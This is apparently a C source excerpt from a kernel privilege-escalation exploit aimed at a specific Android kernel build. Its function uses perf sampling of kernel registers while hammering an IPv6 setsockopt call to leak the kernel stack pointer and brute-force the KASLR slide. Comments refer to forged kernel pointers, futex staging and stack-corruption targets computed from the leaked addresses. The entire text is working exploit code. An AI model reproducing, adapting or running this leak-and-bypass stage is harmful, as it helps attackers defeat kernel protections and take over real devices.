#define REG_SP 31

/* do_ipv6_setsockopt in this build (kernel/vmlinux_y7s_A11.sym); the next
 * symbol is compat_ipv6_setsockopt, so the body spans 0x13F8 bytes. */
#define Y7S_DO_IPV6_SETSOCK_STATIC 0xffffff800906871cULL
#define Y7S_DO_IPV6_SETSOCK_SPAN   0x13F8ULL
#define Y7S_COPY_SP_INPAGE         0x3C20ULL   /* == G3_W_INPAGE - 0x30 */
#define Y7S_KASLR_MAX              0x40000000ULL
#define Y7S_KASLR_STEP             0x200000ULL
#define SP_MAX                    1024

/* ------------------------------------------------------------------ */
/* [0]+[2] SLIDE + WINDOW, measured together                           */
/*                                                                     */
/* Both are self-calibrating: the thread hammers the exact stamping    */
/* call (MCAST_JOIN_SOURCE_GROUP, family 0 -> -EADDRNOTAVAIL) while    */
/* perf samples its own kernel stack, then every 2 MiB-aligned slide   */
/* candidate is tested against ONE structural fact: a sample taken     */
/* inside do_ipv6_setsockopt must exist at *identical* SP words whose  */
/* in-page offset is exactly G3_W_INPAGE-0x30.  A wrong slide puts the */
/* window on unrelated code and cannot reproduce that.                 */
/*                                                                     */
/* Why not the old "min sample IP" trick: on boot 3618ed65 it returned */
/* 0x167d600000 while the real offset was 0x167c600000, because the    */
/* sampling window happened to contain no IP in the image's first 2 MiB*/
/* block.  A wrong slide silently poisons every forged pointer.        */
/*                                                                     */
/* SAFETY: runs before the futex staging.  It writes 264 zero bytes at */
/* W and touches no kernel state.                                      */
/* ------------------------------------------------------------------ */
static int setsp_probe(uint64_t *out_copy_sp)
{
    struct perf_event_attr a;
    size_t pgsz;
    void *ring;
    volatile struct perf_event_mmap_page *mp;
    unsigned char *base;
    uint64_t mask, tail = 0, t0;
    uint64_t ips[SP_MAX], sps[SP_MAX];
    unsigned char buf[G3_W_SIZE];
    uint32_t self_tid = (uint32_t)syscall(SYS_gettid);
    uint32_t self_pid = (uint32_t)getpid();
    int fd = -1, sock = -1, ns = 0, alien = 0, bad_errno = 0;
    int i, j, best_n = 0;
    uint64_t best_slide = 0, best_sp = 0;
    int rc = -1;

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 200;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << REG_SP) | (1ULL << 32 /*PC*/);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    for (i = 0; i < 3 && fd < 0; i++)
        fd = (int)perf_open_raw(&a, 0, -1, -1, 0);
    if (fd < 0) {
        lg("[setsp] perf open errno=%d\n", errno);
        return -1;
    }
    pgsz = (size_t)sysconf(_SC_PAGESIZE);
    ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) {
        lg("[setsp] mmap errno=%d\n", errno);
        close(fd);
        return -1;
    }
    mp = (volatile struct perf_event_mmap_page *)ring;
    base = (unsigned char *)ring + pgsz;
    mask = 2 * pgsz - 1;

    sock = socket(AF_INET6, SOCK_DGRAM, 0);
    if (sock < 0) {
        lg("[setsp] socket errno=%d\n", errno);
        goto out;
    }
    memset(buf, 0, sizeof(buf));    /* family 0 -> never walks multicast */

    t0 = mono_ms();
    for (i = 0; i < 6000 && ns < SP_MAX; i++) {
        uint64_t head;

        if (mono_ms() - t0 > KSP_WALL_MS) {
            lg("[setsp] wall-clock cap at iter=%d samples=%d\n", i, ns);
            break;
        }
        errno = 0;
        j = setsockopt(sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                       buf, (socklen_t)sizeof(buf));
        if (j != -1 || errno != EADDRNOTAVAIL) {
            bad_errno++;
            if (bad_errno <= 3)
                lg("[setsp] setsockopt rc=%d errno=%d (expected -1/%d)\n",
                   j, errno, EADDRNOTAVAIL);
        }

        __sync_synchronize();
        head = mp->data_head;
        __sync_synchronize();
        while (tail != head) {
            uint64_t off = tail & mask;
            unsigned char rec[64];
            size_t first = 2 * pgsz - (size_t)off;
            struct { uint32_t type; uint16_t misc; uint16_t size; } h;
            if (first > sizeof(rec)) first = sizeof(rec);
            memcpy(rec, base + off, first);
            if (first < sizeof(rec)) {
                size_t rest = sizeof(rec) - first;
                if (rest > 2 * pgsz) rest = 2 * pgsz;
                memcpy(rec + first, base, rest);
            }
            memcpy(&h, rec, sizeof(h));
            if (h.size < 8 || h.size > sizeof(rec)) break;
            if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
                uint64_t ip, tidw, abi, sp;
                memcpy(&ip, rec + 8, 8);
                memcpy(&tidw, rec + 16, 8);
                memcpy(&abi, rec + 24, 8);
                memcpy(&sp, rec + 32, 8);
                if ((uint32_t)(tidw & 0xFFFFFFFFu) == self_pid &&
                    (uint32_t)(tidw >> 32) == self_tid && abi == 2 &&
                    sp >= 0xFFFFFF8000000000ULL && ns < SP_MAX) {
                    ips[ns] = ip;
                    sps[ns] = sp;
                    ns++;
                } else {
                    alien++;
                }
            }
            tail += h.size;
        }
    }
    if (bad_errno) {
        lg("[setsp] the kernel did not answer -EADDRNOTAVAIL -> STOP\n");
        goto out;
    }
    lg("[setsp] samples=%d (other/foreign=%d)\n", ns, alien);
    if (ns < 8) {
        lg("[setsp] too few samples -> STOP\n");
        goto out;
    }

    /* --- slide calibration ------------------------------------------- */
    {
        uint64_t slide;

        for (slide = 0; slide <= Y7S_KASLR_MAX; slide += Y7S_KASLR_STEP) {
            uint64_t lo = Y7S_DO_IPV6_SETSOCK_STATIC + slide;
            uint64_t hi = lo + Y7S_DO_IPV6_SETSOCK_SPAN;
            uint64_t one = 0;
            int cnt = 0, bad = 0, k;

            for (k = 0; k < ns; k++) {
                if (ips[k] < lo || ips[k] >= hi) continue;
                if (!cnt) one = sps[k];
                else if (sps[k] != one) bad++;
                cnt++;
            }
            if (cnt >= KSP_NEED_AGREE && !bad &&
                (one & 0x3FFFULL) == Y7S_COPY_SP_INPAGE) {
                if (cnt > best_n) {
                    best_n = cnt;
                    best_slide = slide;
                    best_sp = one;
                }
            }
        }
    }
    if (!best_n) {
        lg("[setsp] no slide candidate reproduces %d samples at in-page %#llx "
           "-> STOP (no kernel write)\n", KSP_NEED_AGREE,
           (unsigned long long)Y7S_COPY_SP_INPAGE);
        goto out;
    }
    lg("[setsp] slide=%#llx  copy_sp=%#llx  in-page=%#llx  n=%d\n",
       (unsigned long long)best_slide, (unsigned long long)best_sp,
       (unsigned long long)(best_sp & 0x3FFFULL), best_n);
    if (g_slide && g_slide != best_slide)
        lg("[setsp] NOTE: the min-IP estimate was %#llx, calibrated %#llx "
           "(the calibrated one wins)\n",
           (unsigned long long)g_slide, (unsigned long long)best_slide);
    g_slide = best_slide;

    {
        uint64_t e = (best_sp & ~0x3FFFULL) + G3_E_INPAGE;

        lg("[setsp] E=%#llx W=%#llx waiter=%#llx  (E-W=%#llx)\n",
           (unsigned long long)e, (unsigned long long)(best_sp + 0x30ULL),
           (unsigned long long)(best_sp + 0x30ULL + 0x90ULL),
           (unsigned long long)(e - (best_sp + 0x30ULL)));
    }
    *out_copy_sp = best_sp;
    rc = 0;
out:
    if (sock >= 0) close(sock);
    munmap(ring, 3 * pgsz);
    (void)ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    close(fd);
    return rc;
}
